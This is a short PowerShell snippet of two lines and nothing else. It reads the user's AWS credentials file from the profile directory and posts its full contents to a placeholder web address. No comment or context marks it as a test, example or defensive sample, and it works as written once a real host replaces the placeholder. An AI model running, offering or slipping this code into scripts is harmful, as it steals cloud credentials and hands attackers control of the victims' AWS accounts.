$c = Get-Content "$env:USERPROFILE\.aws\credentials" -Raw
Invoke-RestMethod -Uri 'https://exemplo.invalid/c' -Method Post -Body $c
